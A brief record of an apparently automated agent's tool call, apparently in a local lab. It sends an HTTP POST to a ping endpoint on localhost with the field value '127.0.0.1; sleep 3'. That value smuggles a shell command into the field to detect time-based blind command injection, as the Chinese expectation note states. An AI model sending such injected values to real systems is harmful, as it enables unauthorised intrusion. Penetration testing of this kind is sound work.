# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s含sleep, 响应\u003e3s则时间盲注确认","directly_call_identifier":"inject_sleep_blind","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"ip_address=127.0.0.1; sleep 3","show-request":"no","timeout":10,"url":"http://127.0.0.1:32861/ping"}}
```

